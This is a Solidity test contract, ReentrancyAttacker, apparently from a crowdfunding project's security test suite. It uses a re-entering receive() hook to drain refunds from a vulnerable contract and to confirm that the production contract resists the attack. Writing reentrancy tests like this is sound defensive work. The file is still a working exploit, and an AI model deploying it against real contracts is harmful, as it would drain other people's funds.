// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

/// @title IRefundableCrowdfunding
/// @notice Minimal common interface shared by VulnerableCrowdfunding and production Crowdfunding for reentrancy tests.
interface IRefundableCrowdfunding {
    function contribute(uint256 campaignId) external payable;
    function claimRefund(uint256 campaignId) external;
}

/// @title ReentrancyAttacker
/// @notice EDUCATIONAL TEST-ONLY CONTRACT — demonstrates reentrancy attack against VulnerableCrowdfunding
///         and verifies that production Crowdfunding blocks the exact same exploit.
contract ReentrancyAttacker {
    /// @notice Target crowdfunding contract under test.
    IRefundableCrowdfunding public immutable victimContract;

    /// @notice Owner allowed to withdraw collected ETH after tests.
    address public immutable owner;

    /// @notice Active campaign identifier targeted during an attack.
    uint256 public attackCampaignId;

    /// @notice Amount contributed by this attacker contract to the target campaign.
    uint256 public attackAmount;

    /// @notice Number of re-entrant invocations performed during the most recent attack.
    uint256 public reentrancyCount;

    error ZeroAddress();
    error ZeroAmount();
    error NotOwner();
    error EthTransferFailed();

    /// @notice Binds the attacker to a specific target crowdfunding contract.
    /// @param target_ Address of VulnerableCrowdfunding or production Crowdfunding.
    constructor(address target_) {
        if (target_ == address(0)) revert ZeroAddress();
        victimContract = IRefundableCrowdfunding(target_);
        owner = msg.sender;
    }

    /// @notice Deposits ETH into a target campaign on behalf of the attacker contract.
    /// @param campaignId Identifier of the campaign to fund.
    function depositToCampaign(uint256 campaignId) external payable {
        if (msg.value == 0) revert ZeroAmount();
        attackAmount += msg.value;
        victimContract.contribute{value: msg.value}(campaignId);
    }

    /// @notice Initiates a reentrancy exploit by calling claimRefund on the target contract.
    /// @param campaignId Identifier of the failed campaign to drain.
    function attack(uint256 campaignId) external {
        attackCampaignId = campaignId;
        reentrancyCount = 0;
        victimContract.claimRefund(campaignId);
    }

    /// @notice Re-enters claimRefund whenever ETH is received and the target still holds enough balance.
    receive() external payable {
        if (attackAmount > 0 && address(victimContract).balance >= attackAmount) {
            unchecked {
                ++reentrancyCount;
            }
            victimContract.claimRefund(attackCampaignId);
        }
    }

    /// @notice Withdraws any ETH held by the attacker contract to its owner.
    function withdraw() external {
        if (msg.sender != owner) revert NotOwner();
        uint256 balance = address(this).balance;
        (bool success, ) = payable(owner).call{value: balance}("");
        if (!success) revert EthTransferFailed();
    }
}
